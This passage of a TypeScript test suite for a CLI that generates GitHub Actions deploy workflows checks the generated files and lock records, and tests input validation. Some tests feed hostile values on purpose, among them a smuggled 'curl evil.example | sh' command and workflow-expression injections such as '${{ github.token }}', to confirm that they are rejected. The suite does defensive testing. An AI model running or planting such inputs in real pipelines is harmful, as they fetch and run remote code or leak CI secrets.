        "app-url": "${{ steps.tailor-preview-deploy.outputs.app-url }}",
        "app-urls": "${{ steps.tailor-preview-deploy.outputs.app-urls }}",
        "console-urls": "${{ steps.tailor-preview-deploy.outputs.console-urls }}",
      });
      expect(updated.jobs.e2e).toEqual({
        needs: "tailor-preview-deploy",
        "runs-on": "ubuntu-latest",
        steps: [{ run: "echo ${{ needs.tailor-preview-deploy.outputs.app-url }}" }],
      });
    },
  );

  describe("preview: re-running on a workflow whose concurrency was on the deploy job", () => {
    const opts = () =>
      ({
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
      }) as const;
    const wf = () => path.join(testDir, ".github/workflows/tailor-my-app-preview.yml");
    const topLevelConcurrency = /^concurrency:\n(?: {2}.*\n)+\n/m;
    const jobConcurrency =
      "    concurrency:\n" +
      "      group: tailor-preview-my-app-${{ github.event.pull_request.number }}\n" +
      "      cancel-in-progress: true\n";
    const userConcurrency =
      "concurrency:\n" +
      "  group: mine-${{ github.workflow }}-${{ github.event.pull_request.number }}\n" +
      "  cancel-in-progress: true\n\n";
    const writeLegacy = (generated: string, topLevel: string) => {
      expect(generated).toMatch(topLevelConcurrency);
      const legacy = generated
        .replace(topLevelConcurrency, topLevel)
        .replace("    outputs:\n", `${jobConcurrency}    outputs:\n`);
      expect(legacy).toContain(jobConcurrency);
      fs.writeFileSync(wf(), legacy);
      const lock = readLock(testDir);
      const [target] = lock?.targets ?? [];
      if (!lock || !target) throw new Error("expected a lock target");
      writeLock(testDir, {
        ...lock,
        targets: [
          {
            ...target,
            templateVersion: TEMPLATE_VERSION - 1,
            contentHash: computeManagedHash(legacy, target.generatedIds),
          },
        ],
      });
    };

    test("moves it to the top level", async () => {
      await setupTarget(opts());
      const generated = fs.readFileSync(wf(), "utf-8");
      writeLegacy(generated, "");

      await setupTarget(opts());

      expect(fs.readFileSync(wf(), "utf-8")).toBe(generated);
    });

    test("keeps a top-level concurrency the user added", async () => {
      await setupTarget(opts());
      const generated = fs.readFileSync(wf(), "utf-8");
      writeLegacy(generated, userConcurrency);

      await setupTarget(opts());

      expect(fs.readFileSync(wf(), "utf-8")).toBe(
        generated.replace(topLevelConcurrency, userConcurrency),
      );
    });
  });

  describe("preview: requirement", () => {
    async function generatePreview(extra: { require?: "ready" | "label" }) {
      await setupTarget({
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west",
        ...extra,
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
      });
      return fs.readFileSync(
        path.join(testDir, ".github/workflows/tailor-my-app-preview.yml"),
        "utf-8",
      );
    }

    test("deploys every PR, drafts included, when nothing is required", async () => {
      const content = await generatePreview({});

      expect(content).toContain("types: [opened, synchronize, reopened]");
      expect(content).not.toContain("pull_request.draft");
      expect(content).not.toContain("pull_request.labels");
    });

    test("skips draft PRs and deploys when the draft is marked ready for review when ready is required", async () => {
      const content = await generatePreview({ require: "ready" });

      expect(content).toContain("types: [opened, synchronize, reopened, ready_for_review]");
      expect(content).toContain("!github.event.pull_request.draft");
      expect(content).not.toContain("pull_request.labels");
    });

    test("deploys only labeled PRs, drafts included, when a label is required", async () => {
      const content = await generatePreview({ require: "label" });

      expect(content).toContain("types: [labeled, synchronize, reopened]");
      expect(content).toContain("pull_request.labels");
      expect(content).not.toContain("pull_request.draft");
    });

    test("still guards fork PRs whatever is required", async () => {
      for (const require of [undefined, "ready", "label"] as const) {
        const content = await generatePreview({ require });

        expect(content).toContain("!github.event.pull_request.head.repo.fork");
      }
    });

    test("records the requirement in the lock so update regenerates the same workflow", async () => {
      await generatePreview({ require: "ready" });

      expect(readLock(testDir)?.targets[0]).toMatchObject({ inputs: { require: "ready" } });
    });

    test("records that nothing is required when no requirement is given", async () => {
      await generatePreview({});

      expect(readLock(testDir)?.targets[0]).toMatchObject({ inputs: { require: null } });
    });

    test("switches an existing target to deploying drafts when it is generated again without the requirement", async () => {
      await generatePreview({ require: "ready" });

      const content = await generatePreview({});

      expect(content).not.toContain("pull_request.draft");
      expect(readLock(testDir)?.targets[0]).toMatchObject({ inputs: { require: null } });
    });
  });

  test("preview: rejects an invalid region", async () => {
    await expect(
      setupTarget({
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west ${{ evil }}",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
      }),
    ).rejects.toThrow(/Invalid region/);
  });

  test("enables migration-drift-check step and lock flag when loadHasMigrations returns true", async () => {
    await setupTarget(
      baseOptions({ workspaceName: "my-app", loadHasMigrations: async () => true }),
    );
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("tailor-migration-drift-check");
    const lock = readLock(testDir);
    expect(lock?.targets[0]).toMatchObject({ inputs: { migrationDriftCheck: true } });
  });

  describe("migration test", () => {
    const enabled = (overrides: Partial<BranchSetupOptions> = {}) =>
      baseOptions({
        workspaceName: "my-app",
        loadHasMigrations: async () => true,
        migrationTest: true,
        ...overrides,
      });
    const readWorkflow = () =>
      parseYAML(
        fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8"),
      ) as Workflow;

    test("generates the job with the default label and clone data, and records the inputs in the lock", async () => {
      using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});

      await setupTarget(enabled());

      expect(warn).not.toHaveBeenCalled();
      expect(readWorkflow().jobs["tailor-migration-test"]?.if).toContain(
        "github.event.label.name == 'tailor:migration-test'",
      );
      expect(readLock(testDir)?.targets[0]).toMatchObject({
        inputs: {
          migrationTest: true,
          migrationTestLabel: "tailor:migration-test",
        },
      });
    });

    test("records and renders a custom label and dedicated environment", async () => {
      await setupTarget(
        enabled({
          migrationTestLabel: "run-migration-test",
          migrationTestEnvironment: "prod-source",
        }),
      );

      const job = readWorkflow().jobs["tailor-migration-test"]!;
      expect(job.environment).toBe("prod-source");
      expect(job.if).toContain("github.event.label.name == 'run-migration-test'");
      expect(readLock(testDir)?.targets[0]).toMatchObject({
        inputs: {
          migrationTestLabel: "run-migration-test",
          migrationTestEnvironment: "prod-source",
        },
      });
    });

    test.each([undefined, "STG"])(
      "warns that the job stays in the deploy environment beside a split plan environment (--migration-test-environment %s)",
      async (migrationTestEnvironment) => {
        using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});

        await setupTarget(
          enabled({ environment: "stg", splitPlanEnvironment: true, migrationTestEnvironment }),
        );

        expect(warn.mock.calls).toEqual([
          [
            ".github/workflows/tailor-my-app.yml: the migration test job, which runs pull " +
              'request code, stays in the deploy environment "stg" under ' +
              "--split-plan-environment. Re-run `tailor setup ci branch` with " +
              "--migration-test-environment set to an environment of its own.",
          ],
        ]);
      },
    );

    test("does not warn when the job has its own environment beside a split plan environment", async () => {
      using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});

      await setupTarget(
        enabled({
          environment: "stg",
          splitPlanEnvironment: true,
          migrationTestEnvironment: "stg-migration-test",
        }),
      );

      expect(warn).not.toHaveBeenCalled();
    });

    test("rejects enabling it for a config without TailorDB migrations", async () => {
      await expect(setupTarget(enabled({ loadHasMigrations: async () => false }))).rejects.toThrow(
        /--migration-test.*migrations/,
      );
    });

    test.each<Partial<BranchSetupOptions>>([
      { migrationTestLabel: "x" },
      { migrationTestEnvironment: "x" },
      { migrationTestData: "clone" },
    ])("rejects %o without --migration-test", async (overrides) => {
      await expect(
        setupTarget(
          baseOptions({
            workspaceName: "my-app",
            loadHasMigrations: async () => true,
            ...overrides,
          }),
        ),
      ).rejects.toThrow(/require --migration-test/);
    });

    test("runs the job on seed data and records it in the lock", async () => {
      const dataDir = path.join(testDir, "seed/data");
      fs.mkdirSync(dataDir, { recursive: true });

      await setupTarget(
        enabled({
          migrationTestData: "seed",
          loadSeedSettings: async () => ({ datasets: {}, dataDir }),
        }),
      );

      expect(
        readWorkflow().jobs["tailor-migration-test"]?.steps.find(
          (step) => step.id === "tailor-migration-test",
        )?.run,
      ).toContain("tailordb migration test --data seed --yes --json >");
      expect(readLock(testDir)?.targets[0]?.inputs.migrationTestData).toBe("seed");
    });

    test("does not record the default clone data in the lock", async () => {
      await setupTarget(enabled({ migrationTestData: "clone" }));

      expect(readLock(testDir)?.targets[0]?.inputs).not.toHaveProperty("migrationTestData");
    });

    test.each([
      {
        name: "seedPlugin",
        settings: null,
        message: /--migration-test-data seed needs seedPlugin/,
      },
      {
        name: "a seed data directory",
        settings: { datasets: {}, dataDir: "/nonexistent/data" },
        message: /Seed data directory not found: \/nonexistent\/data.*--migration-test-data seed/,
      },
    ])("rejects seed data without $name", async ({ settings, message }) => {
      await expect(
        setupTarget(enabled({ migrationTestData: "seed", loadSeedSettings: async () => settings })),
      ).rejects.toThrow(message);
    });

    test("rejects a data kind that is neither clone nor seed, which a tampered lock could carry", async () => {
      await expect(
        setupTarget(
          enabled({ migrationTestData: "clone; curl evil.example | sh" as unknown as "clone" }),
        ),
      ).rejects.toThrow(/Invalid --migration-test-data/);
    });

    test("rejects a label longer than GitHub's 50 character limit", async () => {
      await expect(setupTarget(enabled({ migrationTestLabel: "a".repeat(51) }))).rejects.toThrow(
        /Invalid --migration-test-label.*50/,
      );
      await expect(
        setupTarget(enabled({ migrationTestLabel: "a".repeat(50) })),
      ).resolves.toBeDefined();
    });

    test.each(["has'quote", "bad\nlabel", ""])("rejects the unsafe label %j", async (label) => {
      await expect(setupTarget(enabled({ migrationTestLabel: label }))).rejects.toThrow(
        /Invalid --migration-test-label/,
      );
    });
  });

  test("enables seed-validate step and lock flag when loadHasSeeds returns true", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app", loadHasSeeds: async () => true }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("tailor-seed-validate");
    const lock = readLock(testDir);
    expect(lock?.targets[0]).toMatchObject({ inputs: { seedValidate: true } });
  });

  describe("--seed", () => {
    const seedSettings =
      (
        overrides: {
          machineUserName?: string;
          datasets?: Record<string, string[]>;
          dataDir?: string;
        } = {},
      ) =>
      async () => ({
        machineUserName: "admin",
        datasets: {},
        dataDir: path.join(testDir, "seed/data"),
        ...overrides,
      });

    test("seeds after each deploy and records the datasets in the lock", async () => {
      fs.mkdirSync(path.join(testDir, "seed/data/cogs"), { recursive: true });
      fs.mkdirSync(path.join(testDir, "seed/data/shipments"), { recursive: true });

      await setupTarget(
        baseOptions({
          workspaceName: "my-app",
          seed: { datasets: ["preview", "cogs"] },
          loadHasSeeds: async () => true,
          loadSeedSettings: seedSettings({ datasets: { preview: ["shipments"] } }),
        }),
      );

      const wf = fs.readFileSync(
        path.join(testDir, ".github/workflows/tailor-my-app.yml"),
        "utf-8",
      );
      expect(wf).toContain(
        "pnpm exec tailor seed apply --upsert --truncate=false --skip-idp=false --no-base=false --dataset preview --dataset cogs",
      );
      const target = readLock(testDir)?.targets[0];
      expect(target?.inputs.seed).toEqual({ datasets: ["preview", "cogs"] });
      expect(target?.generatedIds).toContain("tailor-deploy/tailor-seed");
    });

    test("reads the machine user, datasets, and data directory from seedPlugin in the app's config", async () => {
      const appDir = path.join(testDir, "apps/seeded");
      fs.mkdirSync(path.join(appDir, "seed/data/cogs"), { recursive: true });
      fs.writeFileSync(
        path.join(appDir, "tailor.config.ts"),
        [
          `import { defineConfig, definePlugins } from "@tailor-platform/sdk";`,
          `import { seedPlugin } from "${import.meta.resolve("@tailor-platform/sdk/plugin/seed")}";`,
          `export default defineConfig({ name: "seeded" });`,
          `export const plugins = definePlugins(`,
          `  seedPlugin({ distPath: "./seed", machineUserName: "admin", datasets: { preview: ["cogs"] } }),`,
          `);`,
          ``,
        ].join("\n"),
      );
      const options = (datasets: string[]) =>
        baseOptions({
          workspaceName: "seeded",
          dir: "apps/seeded",
          seed: { datasets },
          force: true,
        });

      await setupTarget(options(["preview", "cogs"]));
      await expect(setupTarget(options(["shipments"]))).rejects.toThrow(
        `Unknown seed dataset "shipments". Datasets in seedPlugin options: preview. ` +
          `It is not a directory in ${path.join(appDir, "seed/data")} either.`,
      );
    });

    test("keeps a user step right after the deploy step as seeding is turned on and off", async () => {
      fs.mkdirSync(path.join(testDir, "seed/data"), { recursive: true });
      const file = path.join(testDir, ".github/workflows/tailor-my-app.yml");
      const deployStepIds = (): unknown[] =>
        (parseYAML(fs.readFileSync(file, "utf-8")) as GeneratedWorkflow).jobs[
          "tailor-deploy"
        ]?.steps.map((step) => step.id) ?? [];
      const seedOff = baseOptions({ workspaceName: "my-app" });
      const seedOn = baseOptions({
        workspaceName: "my-app",
        seed: { datasets: [] },
        loadSeedSettings: seedSettings(),
      });

      await setupTarget(seedOff);
      fs.writeFileSync(
        file,
        fs
          .readFileSync(file, "utf-8")
          .replace(
            "      - id: tailor-slack-prereq\n",
            "      - id: smoke\n        run: echo smoke\n      - id: tailor-slack-prereq\n",
          ),
      );

      await setupTarget(seedOn);
      const ids = deployStepIds();
      expect(ids.slice(ids.indexOf("tailor-apply"), ids.indexOf("tailor-apply") + 3)).toEqual([
        "tailor-apply",
        "smoke",
        "tailor-seed",
      ]);

      await setupTarget(seedOff);
      expect(deployStepIds()).not.toContain("tailor-seed");
      expect(deployStepIds()).toContain("smoke");
      expect(readLock(testDir)?.targets[0]?.inputs.seed).toBeUndefined();
    });

    test("seeds the preview workspace of a preview target", async () => {
      fs.mkdirSync(path.join(testDir, "seed/data"), { recursive: true });
      await setupTarget({
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
        seed: { datasets: [] },
        loadSeedSettings: seedSettings(),
      });

      const wf = fs.readFileSync(
        path.join(testDir, ".github/workflows/tailor-my-app-preview.yml"),
        "utf-8",
      );
      expect(wf).toContain("pnpm exec tailor seed apply --truncate --yes");
      expect(readLock(testDir)?.targets[0]?.inputs.seed).toEqual({ datasets: [] });
    });

    test.each([
      {
        name: "a config without seedPlugin",
        loadSeedSettings: async () => null,
        datasets: [],
        message:
          "--seed needs seedPlugin from @tailor-platform/sdk/plugin/seed in tailor.config.ts. " +
          "Fix seedPlugin, or regenerate the workflow without --seed.",
      },
      {
        name: "a seedPlugin without machineUserName",
        loadSeedSettings: seedSettings({ machineUserName: undefined }),
        datasets: [],
        message: "--seed needs the machineUserName option of seedPlugin",
      },
      {
        name: "an unknown dataset",
        loadSeedSettings: seedSettings({ datasets: { preview: ["cogs"] } }),
        dirs: ["cogs"],
        datasets: ["typo"],
        message: 'Unknown seed dataset "typo". Datasets in seedPlugin options: preview.',
      },
      {
        name: "an invalid dataset name",
        loadSeedSettings: seedSettings(),
        datasets: ["bad name"],
        message: '"bad name" is not a valid dataset name.',
      },
      {
        name: "a seedPlugin without distPath",
        loadSeedSettings: seedSettings({ dataDir: undefined }),
        datasets: [],
        message: "--seed needs the distPath option of seedPlugin",
      },
      {
        name: "a missing seed data directory without datasets",
        loadSeedSettings: seedSettings(),
        datasets: [],
        message: "Seed data directory not found:",
      },
      {
        name: "a dataset directory spelled in another case",
        loadSeedSettings: seedSettings(),
        dirs: ["preview"],
        datasets: ["Preview"],
        message: 'Unknown seed dataset "Preview".',
      },
      {
        name: "a configured dataset that lists a missing directory",
        loadSeedSettings: seedSettings({ datasets: { preview: ["cogs", "missing"] } }),
        dirs: ["cogs"],
        datasets: ["preview"],
        message: (dir: string) =>
          `Dataset "preview" in seedPlugin options lists "missing", but ${path.join(dir, "seed/data/missing")} is not a directory`,
      },
    ])(
      "rejects $name before writing anything",
      async ({ loadSeedSettings, dirs, datasets, message }) => {
        for (const dir of dirs ?? []) {
          fs.mkdirSync(path.join(testDir, "seed/data", dir), { recursive: true });
        }
        await expect(
          setupTarget(
            baseOptions({ workspaceName: "my-app", seed: { datasets }, loadSeedSettings }),
          ),
        ).rejects.toThrow(typeof message === "string" ? message : message(testDir));

        expect(fs.existsSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"))).toBe(
          false,
        );
        expect(readLock(testDir)).toBeNull();
      },
    );

    test("rejects seeding a target that deploys several apps", async () => {
      fs.writeFileSync(
        path.join(testDir, "package.json"),
        JSON.stringify({ private: true, devDependencies: { "@tailor-platform/sdk": "1.0.0" } }),
      );
      for (const dir of ["apps/erp/backend", "apps/users/backend"]) {
        fs.mkdirSync(path.join(testDir, dir), { recursive: true });
        fs.writeFileSync(
          path.join(testDir, dir, "tailor.config.ts"),
          `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "app" });\n`,
        );
      }

      await expect(
        setupTarget(
          baseOptions({
            workspaceName: "erp",
            dir: ["apps/erp/backend", "apps/users/backend"],
            seed: { datasets: [] },
            loadSeedSettings: seedSettings(),
          }),
        ),
      ).rejects.toThrow("--seed is supported only for a target that deploys one app.");
    });
  });

  describe("--paths", () => {
    const writeApp = (dir: string): void => {
      fs.mkdirSync(path.join(testDir, dir), { recursive: true });
      fs.writeFileSync(
        path.join(testDir, dir, "tailor.config.ts"),
        `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "app" });\n`,
      );
    };

    test("extends the workflow's change detection and is recorded in the lock", async () => {
      writeApp("apps/erp/backend");

      await setupTarget(
        baseOptions({
          workspaceName: "erp",
          dir: "apps/erp/backend",
          extraPaths: ["apps/erp/frontend/**", "pnpm-lock.yaml"],
          loadHasMigrations: async () => false,
          loadHasSeeds: async () => false,
        }),
      );

      const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-erp.yml"), "utf-8");
      expect(wf).toContain(
        "path-patterns: |\n            apps/erp/backend/**\n            .github/workflows/tailor-erp.yml\n            apps/erp/frontend/**\n            pnpm-lock.yaml\n",
      );
      expect(readLock(testDir)?.targets[0]?.inputs.paths).toEqual([
        "apps/erp/frontend/**",
        "pnpm-lock.yaml",
      ]);
    });

    test("is rejected for an app at the repository root, whose workflow already runs on every change", async () => {
      await expect(
        setupTarget(baseOptions({ workspaceName: "erp", dir: ".", extraPaths: ["modules/**"] })),
      ).rejects.toThrow(/--paths has no effect when --dir is the repository root/);
    });

    test("accepts literal path characters such as the @ of a scoped package", async () => {
      writeApp("apps/erp/backend");

      await setupTarget(
        baseOptions({
          workspaceName: "erp",
          dir: "apps/erp/backend",
          extraPaths: ["packages/@scope/**"],
          loadHasMigrations: async () => false,
          loadHasSeeds: async () => false,
        }),
      );

      expect(readLock(testDir)?.targets[0]?.inputs.paths).toEqual(["packages/@scope/**"]);
    });

    test.each([
      ["a workflow expression", "${{ github.token }}"],
      ["a line break", "modules/**\nsha-head: x"],
      ["surrounding whitespace", " modules/** "],
      ["a C1 control character (NEL)", "modules/**\u0085sha-head: x"],
      ["a Unicode line separator", "modules/**\u2028sha-head: x"],
      ["a Unicode paragraph separator", "modules/**\u2029sha-head: x"],
    ])("rejects a pattern containing %s", async (_label, pattern) => {
      writeApp("apps/erp/backend");

      await expect(
        setupTarget(
          baseOptions({ workspaceName: "erp", dir: "apps/erp/backend", extraPaths: [pattern] }),
        ),
      ).rejects.toThrow(/Invalid --paths/);
    });

    test.each([
      "apps/[id]/**",
      "apps/?/**",
      "apps/{a,b}/**",
      "apps/a+/**",
      "apps/(group)/**",
      "apps\\a/**",
    ])(
      "rejects %s, whose glob characters the change detection does not support",
      async (pattern) => {
        writeApp("apps/erp/backend");

        await expect(
          setupTarget(
            baseOptions({ workspaceName: "erp", dir: "apps/erp/backend", extraPaths: [pattern] }),
          ),
        ).rejects.toThrow(/Invalid --paths .*only `\*`, `\*\*`, and a leading `!`/);
      },
    );
  });

  describe("multiple --dir", () => {
    const dirs = ["apps/erp/backend", "apps/users/backend"];
    const writeApp = (dir: string): void => {
      fs.writeFileSync(
        path.join(testDir, "package.json"),
        JSON.stringify({ private: true, devDependencies: { "@tailor-platform/sdk": "1.0.0" } }),
      );
      fs.mkdirSync(path.join(testDir, dir), { recursive: true });
      fs.writeFileSync(
        path.join(testDir, dir, "tailor.config.ts"),
        `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "${path.basename(path.dirname(dir))}" });\n`,
      );
    };

    test("deploys every app from one workflow and records each app directory in the lock", async () => {
      dirs.forEach(writeApp);

      await setupTarget(
        baseOptions({
          workspaceName: "erp",
          dir: dirs,
          loadHasMigrations: async (configPath) => configPath.includes("/users/"),
          loadHasSeeds: async () => false,
        }),
      );

      const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-erp.yml"), "utf-8");
      expect(wf).toContain(
        "TAILOR_CONFIG_PATH: apps/erp/backend/tailor.config.ts,apps/users/backend/tailor.config.ts",
      );
      const inputs = readLock(testDir)?.targets[0]?.inputs ?? {};
      expect(inputs).toMatchObject({
        dir: ".",
        apps: [
          { dir: "apps/erp/backend", migrationDriftCheck: false, seedValidate: false },
          { dir: "apps/users/backend", migrationDriftCheck: true, seedValidate: false },
        ],
      });
      expect(Object.keys(inputs).slice(-3)).toEqual(["erdPreview", "apps", "restrictDispatch"]);
    });

    test("requires @tailor-platform/sdk in the root package.json, because the multi-config run starts from the repository root", async () => {
      dirs.forEach(writeApp);
      fs.writeFileSync(
        path.join(testDir, "package.json"),
        JSON.stringify({ name: "repo", private: true, devDependencies: { oxfmt: "1.0.0" } }),
      );

      await expect(setupTarget(baseOptions({ workspaceName: "erp", dir: dirs }))).rejects.toThrow(
        /Add @tailor-platform\/sdk to the dependencies of package\.json/,
      );
    });

    test("rejects --migration-test, which supports a single app directory only", async () => {
      dirs.forEach(writeApp);

      await expect(
        setupTarget(
          baseOptions({
            workspaceName: "erp",
            dir: dirs,
            loadHasMigrations: async () => true,
            migrationTest: true,
          }),
        ),
      ).rejects.toThrow(/--migration-test is not supported with several --dir/);
    });

    test("requires --name, because no single config names a workflow that deploys several apps", async () => {
      dirs.forEach(writeApp);

      await expect(
        setupTarget(baseOptions({ workspaceName: undefined, dir: dirs })),
      ).rejects.toThrow(/--name is required when --dir is given more than once/);
    });

    test("previews the ERD of every namespace owned by each app, recording the owner in the lock", async () => {
      dirs.forEach(writeApp);

      await setupTarget(
        baseOptions({
          workspaceName: "erp",
          dir: dirs,
          erdPreview: true,
          loadErdNamespaces: async (configPath) =>
            configPath.includes("/erp/") ? ["erp"] : ["users", "audit"],
          loadHasMigrations: async () => false,
          loadHasSeeds: async () => false,
        }),
      );

      const inputs = readLock(testDir)?.targets[0]?.inputs;
      expect(inputs?.erdNamespaces).toEqual(["erp", "users", "audit"]);
      expect(inputs?.apps?.map((app) => [app.dir, app.erdNamespaces])).toEqual([
        ["apps/erp/backend", ["erp"]],
        ["apps/users/backend", ["users", "audit"]],
      ]);
    });

    test("rejects --erd-preview when two apps own the same TailorDB namespace", async () => {
      dirs.forEach(writeApp);

      await expect(
        setupTarget(
          baseOptions({
            workspaceName: "erp",
            dir: dirs,
            erdPreview: true,
            loadErdNamespaces: async () => ["shared"],
          }),
        ),
      ).rejects.toThrow(
        /TailorDB namespace "shared" is owned by both "apps\/erp\/backend" and "apps\/users\/backend"/,
      );
    });

    test("resolves . and .. segments, so an app named twice through them is rejected", async () => {
      dirs.forEach(writeApp);

      await expect(
        setupTarget(
          baseOptions({
            workspaceName: "erp",
            dir: ["apps/erp/backend", "apps/users/../erp/./backend"],
          }),
        ),
      ).rejects.toThrow(/"apps\/erp\/backend" and "apps\/erp\/backend" map to the same step id/);
    });

    test("rejects two --dir values that reach the same config through a symbolic link", async () => {
      writeApp("apps/erp/backend");
      fs.symlinkSync(path.join(testDir, "apps/erp"), path.join(testDir, "apps/alias"));

      await expect(
        setupTarget(
          baseOptions({ workspaceName: "erp", dir: ["apps/erp/backend", "apps/alias/backend"] }),
        ),
      ).rejects.toThrow(/"apps\/erp\/backend" and "apps\/alias\/backend" are the same app/);
    });

    test("rejects directories whose generated step ids would collide", async () => {
      ["apps/a-b", "apps/a/b"].forEach(writeApp);

      await expect(
        setupTarget(baseOptions({ workspaceName: "erp", dir: ["apps/a-b", "apps/a/b"] })),
      ).rejects.toThrow(/"apps\/a-b" and "apps\/a\/b" map to the same step id suffix/);
    });

    test("keeps a user step anchored after the single-directory generate check when a second --dir is added", async () => {
      dirs.forEach(writeApp);
      const noPlugins = { loadHasMigrations: async () => false, loadHasSeeds: async () => false };
      await setupTarget(
        baseOptions({ workspaceName: "erp", dir: "apps/erp/backend", ...noPlugins }),
      );
      const wf = path.join(testDir, ".github/workflows/tailor-erp.yml");
      fs.writeFileSync(
        wf,
        fs
          .readFileSync(wf, "utf-8")
          .replace(
            "          working-directory: apps/erp/backend\n      - id: tailor-drift-check",
            "          working-directory: apps/erp/backend\n      - name: Build frontend\n        run: echo build\n      - id: tailor-drift-check",
          ),
      );

      await setupTarget(baseOptions({ workspaceName: "erp", dir: dirs, ...noPlugins }));

      const steps = (parseYAML(fs.readFileSync(wf, "utf-8")) as GeneratedWorkflow).jobs[
        "tailor-plan"
      ]?.steps.map((step) => step.id ?? step.name);
      expect(steps).toContain("Build frontend");
      expect(steps).toContain("tailor-generate-check-apps-users-backend");
      expect(steps).not.toContain("tailor-generate-check");
    });

    test("records the app id of every config in the lock", async () => {
      dirs.forEach(writeApp);

      await setupTarget(
        baseOptions({
          workspaceName: "erp",
          dir: dirs,
          loadHasMigrations: async () => false,
          loadHasSeeds: async () => false,
        }),
      );

      expect(Object.keys(readLock(testDir)?.appIds ?? {})).toEqual([
        "apps/erp/backend/tailor.config.ts",
        "apps/users/backend/tailor.config.ts",
      ]);
    });
  });

  describe("workspace config", () => {
    const writeWorkspaceConfig = (
      dir: string,
      kind: "workspace-config" | "app-config",
      source: string,
    ): void => {
      fs.mkdirSync(path.join(testDir, dir), { recursive: true });
      fs.writeFileSync(
        path.join(testDir, dir, "tailor.config.ts"),
        `export default Object.defineProperty(${source}, Symbol.for("tailor-platform/sdk"), { value: ${JSON.stringify(kind)} });\n`,
      );
    };
    const TWO_APPS = `{
      db: { "main-db": { files: [] } },
      apps: { shop: { db: ["main-db"] }, admin: { db: ["main-db"] } },
    }`;
    const MIGRATED_DB = `{ files: [], migration: { directory: "./migrations/main" } }`;
    const configLoaders = { loadConfigName: undefined, loadConfigId: undefined };
    // Config modules are cached by path, so each test writes its config to a directory of its own.
    let appDirCount = 0;
    const nextAppDir = (): string => `apps/workspace-${String((appDirCount += 1))}`;

    test("deploys the whole workspace from one step at its directory and records the config under workspaces", async () => {
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, "workspace-config", TWO_APPS);

      await setupTarget(baseOptions({ ...configLoaders, workspaceName: "shop", dir }));
      await setupTarget(baseOptions({ ...configLoaders, workspaceName: "shop", dir }));

      const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-shop.yml"), "utf-8");
      expect(wf).not.toContain("TAILOR_CONFIG_PATH");
      expect(wf.match(/id: tailor-plan$/gm)).toHaveLength(1);
      expect(wf.match(/id: tailor-generate-check$/gm)).toHaveLength(1);
      const lock = readLock(testDir);
      expect(lock).toMatchObject({
        version: 3,
        workspaces: [`${dir}/tailor.config.ts`],
        appIds: {},
      });
      expect(lock?.targets[0]?.inputs).not.toHaveProperty("apps");
    });

    test("keeps the recorded workspace configs and version 3 when it sets up a defineConfig() target", async () => {
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, "workspace-config", TWO_APPS);
      await setupTarget(baseOptions({ ...configLoaders, workspaceName: "shop", dir }));

      await setupTarget(baseOptions({ workspaceName: "legacy" }));

      expect(readLock(testDir)).toMatchObject({
        version: 3,
        workspaces: [`${dir}/tailor.config.ts`],
      });
      expect(Object.keys(readLock(testDir)?.appIds ?? {})).toEqual(["tailor.config.ts"]);
    });

    test("checks migration drift once when a namespace of the workspace has migrations", async () => {
      const dir = nextAppDir();
      writeWorkspaceConfig(
        dir,
        "workspace-config",
        `{
          db: {
            "main-db": { files: [] },
            "ledger-db": { files: [], migration: { directory: "./migrations/ledger" } },
          },
          apps: { shop: { db: ["main-db"] } },
        }`,
      );

      await setupTarget(baseOptions({ ...configLoaders, workspaceName: "shop", dir }));

      const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-shop.yml"), "utf-8");
      expect(wf.match(/id: tailor-migration-drift-check$/gm)).toHaveLength(1);
    });

    test("requires --name for a defineWorkspace() config, which names no workspace", async () => {
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, "workspace-config", TWO_APPS);

      await expect(setupTarget(baseOptions({ ...configLoaders, dir }))).rejects.toThrow(
        /Pass --name.*defineWorkspace\(\)/s,
      );
    });

    test("names the workspace after the application of a defineApp() config", async () => {
      const dir = nextAppDir();
      writeWorkspaceConfig(
        dir,
        "app-config",
        `{ name: "storefront", db: { "main-db": { files: [] } } }`,
      );

      await setupTarget(baseOptions({ ...configLoaders, dir }));

      expect(fs.existsSync(path.join(testDir, ".github/workflows/tailor-storefront.yml"))).toBe(
        true,
      );
      expect(readLock(testDir)).toMatchObject({
        version: 3,
        workspaces: [`${dir}/tailor.config.ts`],
      });
    });

    test.each([
      ["--erd-preview", { erdPreview: true }],
      ["--architecture-preview", { architecturePreview: true }],
    ])("rejects %s for a workspace config", async (option, overrides) => {
      const dir = nextAppDir();
      writeWorkspaceConfig(dir, "workspace-config", TWO_APPS);

      await expect(
        setupTarget(baseOptions({ ...configLoaders, ...overrides, workspaceName: "shop", dir })),
      ).rejects.toThrow(
        `A defineWorkspace() or defineApp() config does not support ${option} yet.`,
      );
      expect(fs.existsSync(path.join(testDir, ".github/tailor.lock"))).toBe(false);
    });

    test.each([
      {
